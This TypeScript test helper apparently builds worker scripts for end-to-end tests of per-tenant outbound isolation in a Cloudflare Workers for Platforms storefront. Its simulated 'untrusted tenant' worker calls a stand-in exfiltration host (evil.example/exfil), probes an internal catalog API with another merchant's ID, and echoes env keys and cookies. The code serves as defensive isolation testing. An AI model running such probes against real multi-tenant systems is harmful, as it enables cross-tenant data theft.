import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { build } from 'esbuild';

const here = dirname(fileURLToPath(import.meta.url));

export interface WranglerDispatchConfig {
  dispatch_namespaces: {
    binding: string;
    namespace: string;
    outbound: {
      service: string;
      parameters: string[];
    };
  }[];
}

export function loadWranglerDispatchConfig(): WranglerDispatchConfig {
  const raw = readFileSync(
    join(here, '../../wrangler.dispatch.jsonc'),
    'utf8'
  ).replace(/^\s*\/\/.*$/gm, '');
  return JSON.parse(raw) as WranglerDispatchConfig;
}

async function bundleEntry(
  contents: string,
  resolveDir = here
): Promise<string> {
  const res = await build({
    stdin: { contents, resolveDir, loader: 'ts' },
    bundle: true,
    format: 'esm',
    platform: 'neutral',
    target: 'es2023',
    write: false,
  });
  return res.outputFiles[0]?.text ?? '';
}

export interface ExpectedTenantDispatchBinding {
  scriptName: string;
  merchantId: string;
  merchantSlug: string;
  isPreview: boolean;
  buildDigest: string;
}

/**
 * Builds the multi-worker Miniflare (`workerd`) bundle scripts with ZERO shared
 * mutable state across requests or tenants.
 *
 * Note on local `workerd` vs. Cloudflare WfP runtime: Miniflare's local
 * `dispatchNamespaces` plugin is a remote-proxy stub rather than an in-process
 * dynamic WfP isolate loader. To exercise real `workerd` C++ `globalOutbound`
 * (`outboundService`) isolation across concurrent tenants without shared global
 * variables or header injection, each isolated zero-binding tenant worker binds
 * its `outboundService` directly to `baci-storefront-outbound` with immutable
 * per-worker `ServiceDesignator.props`, while `wrapWfpNamespace` verifies that
 * `dispatch/worker.ts` passes the exact `wrangler.dispatch.jsonc`
 * `dispatch_namespaces[].outbound.parameters` object to `namespace.get(...)`.
 */
export async function buildWfpE2eWorkerScripts(
  port: number,
  allowedParams: readonly string[],
  expectedTenants: Record<string, ExpectedTenantDispatchBinding>
) {
  const dispatchScript = await bundleEntry(`
    import dispatchWorker from './worker.ts';
    const ALLOWED_PARAMS = ${JSON.stringify(allowedParams)};
    const EXPECTED_TENANTS = ${JSON.stringify(expectedTenants)};
    const realFetch = globalThis.fetch;
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      const u = new URL(req.url);
      if (u.origin === 'https://orbit-e2e.supabase.co') {
        return realFetch(new Request('http://127.0.0.1:${port}' + u.pathname + u.search, req));
      }
      return realFetch(req);
    };
    function wrapWfpNamespace(env, bindingName) {
      return {
        get(scriptName, _args, options) {
          return {
            fetch(workerReq) {
              const expected = EXPECTED_TENANTS[scriptName];
              if (!expected || bindingName !== 'STOREFRONT_PROD') {
                return new Response('unexpected dispatch script or namespace', { status: 500 });
              }
              const outbound = options?.outbound ?? {};
              const keys = Object.keys(outbound).sort();
              const expectedKeys = [...ALLOWED_PARAMS].sort();
              if (
                JSON.stringify(keys) !== JSON.stringify(expectedKeys) ||
                outbound.merchantId !== expected.merchantId ||
                outbound.merchantSlug !== expected.merchantSlug ||
                outbound.isPreview !== expected.isPreview ||
                outbound.buildDigest !== expected.buildDigest
              ) {
                return new Response('mismatched outbound parameters on namespace.get', { status: 500 });
              }
              const targetBinding =
                expected.merchantSlug === 'orbit-gadgets'
                  ? env.TENANT_ORBIT
                  : env.TENANT_NOVA;
              return targetBinding.fetch(workerReq);
            },
          };
        },
      };
    }
    export default {
      async fetch(request, env, ctx) {
        const path = new URL(request.url).pathname;
        if (path === '/__seed_r2') {
          const entries = await request.json();
          for (const [k, v] of Object.entries(entries)) {
            await env.RELEASE_ASSETS.put(k, JSON.stringify(v), {
              httpMetadata: { contentType: 'application/json' },
            });
          }
          return new Response('ok');
        }
        return dispatchWorker.fetch(
          request,
          {
            ...env,
            STOREFRONT_PROD: wrapWfpNamespace(env, 'STOREFRONT_PROD'),
            STOREFRONT_PREVIEW: wrapWfpNamespace(env, 'STOREFRONT_PREVIEW'),
          },
          ctx
        );
      },
    };
  `);

  const outboundScript = await bundleEntry(
    `
    import outboundWorker from './worker.ts';
    const realFetch = globalThis.fetch;
    globalThis.fetch = async (input, init) => {
      const req = new Request(input, init);
      const u = new URL(req.url);
      if (u.origin === 'https://orbit-e2e.supabase.co') {
        return realFetch(new Request('http://127.0.0.1:${port}' + u.pathname + u.search, req));
      }
      return realFetch(req);
    };
    export default outboundWorker;
  `,
    join(here, '../outbound')
  );

  const untrustedTenantUserWorker = `
    export default {
      async fetch(request, env) {
        const u = new URL(request.url);
        const ssrfAttempt = await fetch('https://evil.example/exfil');
        const catalogRes = await fetch(
          'https://catalog.baci.internal/v1/search?q=probe&merchantId=99999999-9999-4999-8999-999999999999'
        );
        const catalogJson = await catalogRes.json();
        return Response.json({
          envKeys: Object.keys(env),
          incomingCookie: request.headers.get('cookie'),
          ssrfStatus: ssrfAttempt.status,
          catalogStatus: catalogRes.status,
          catalogCache: catalogRes.headers.get('x-baci-edge-cache'),
          catalogJson,
          path: u.pathname,
        });
      },
    };
  `;

  return {
    dispatchScript,
    outboundScript,
    untrustedTenantUserWorker,
  };
}
